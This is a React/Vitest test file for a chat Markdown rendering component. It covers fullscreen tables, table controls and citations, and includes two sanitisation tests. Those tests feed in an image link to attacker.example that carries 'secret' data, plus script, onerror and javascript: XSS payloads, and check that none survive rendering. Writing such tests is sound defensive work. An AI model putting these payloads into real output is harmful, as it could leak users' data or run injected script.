import { fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import { parseMarkdownIntoBlocks } from "streamdown";
import { expect, test, vi } from "vitest";

import { MessageResponse } from "./message-response";

const budget = "| 项目 | 费用 |\n| --- | ---: |\n| 餐垫 | 36 |";

test("fullscreen table contains focus and restores the trigger on Escape", async () => {
  render(<MessageResponse>{budget}</MessageResponse>);
  const expand = screen.getByRole("button", { name: "全屏查看" });
  expand.focus();
  fireEvent.click(expand);
  const dialog = await screen.findByRole("dialog");
  await waitFor(() => expect(dialog.contains(document.activeElement)).toBe(true));
  expect(within(dialog).getByRole("cell", { name: "餐垫" })).toBeTruthy();
  expect(within(dialog).getByRole("button", { name: "复制表格" })).toBeTruthy();
  expect(within(dialog).getByRole("button", { name: "下载表格" })).toBeTruthy();
  fireEvent.keyDown(document.activeElement!, { key: "Escape" });
  await waitFor(() => expect(screen.queryByRole("dialog")).toBeNull());
  await waitFor(() => expect(document.activeElement).toBe(expand));
});

test("table actions follow the configured controls in the transcript and preview", async () => {
  const { rerender } = render(
    <MessageResponse controls={{ table: { copy: false, download: false } }}>{budget}</MessageResponse>,
  );
  fireEvent.click(screen.getByRole("button", { name: "全屏查看" }));
  const dialog = await screen.findByRole("dialog");
  expect(within(dialog).queryByRole("button", { name: /复制表格|下载表格/ })).toBeNull();
  fireEvent.click(within(dialog).getByRole("button", { name: "退出全屏" }));
  await waitFor(() => expect(screen.queryByRole("dialog")).toBeNull());
  rerender(<MessageResponse controls={{ table: { fullscreen: false } }}>{budget}</MessageResponse>);
  expect(screen.queryByRole("button", { name: "全屏查看" })).toBeNull();
  expect(screen.getByRole("button", { name: "复制表格" })).toBeTruthy();
});

test("unchanged Markdown still responds to presentation and renderer changes", () => {
  const { rerender, container } = render(<MessageResponse className="before">正文</MessageResponse>);
  rerender(
    <MessageResponse className="after" dir="rtl" components={{ p: ({ children }) => <p title="新版">{children}</p> }}>
      正文
    </MessageResponse>,
  );
  expect(container.firstElementChild?.classList.contains("after")).toBe(true);
  expect(screen.getByTitle("新版").textContent).toBe("正文");
});

test("untrusted Markdown cannot automatically request external or data images", () => {
  const { container } = render(
    <MessageResponse>
      {
        '![外部图片](https://attacker.example/leak?data=secret)\n\n<img src="https://attacker.example/raw">\n\n![内嵌](data:image/png;base64,AAAA)'
      }
    </MessageResponse>,
  );
  expect(container.querySelector('img[src^="https://attacker.example"]')).toBeNull();
  expect(container.querySelector('img[src^="data:"]')).toBeNull();
});

test("Markdown continues sanitizing executable HTML", () => {
  const { container } = render(
    <MessageResponse>
      {'<script>alert(1)</script><img src="x" onerror="alert(1)"><a href="javascript:alert(1)">危险</a>'}
    </MessageResponse>,
  );
  expect(container.querySelector("script, [onerror], [href^='javascript:']")).toBeNull();
});

vi.mock(import("streamdown"), async (importOriginal) => {
  const original = await importOriginal();
  return { ...original, parseMarkdownIntoBlocks: vi.fn(original.parseMarkdownIntoBlocks) };
});

test("uncited text uses only Streamdown's block parse", () => {
  vi.mocked(parseMarkdownIntoBlocks).mockClear();
  render(<MessageResponse citations={[]}>普通正文</MessageResponse>);
  expect(screen.getByText("普通正文")).toBeTruthy();
  expect(parseMarkdownIntoBlocks).toHaveBeenCalledTimes(1);
});

test("cited text reuses Streamdown's block parse for citation placement", () => {
  vi.mocked(parseMarkdownIntoBlocks).mockClear();
  render(
    <MessageResponse
      citations={[
        {
          source: { type: "source", sourceType: "url", id: "doc", url: "https://example.com" },
          startIndex: 0,
          endIndex: 5,
        },
      ]}
    >
      {"First.\n\nSecond."}
    </MessageResponse>,
  );
  expect(parseMarkdownIntoBlocks).toHaveBeenCalledTimes(1);
});
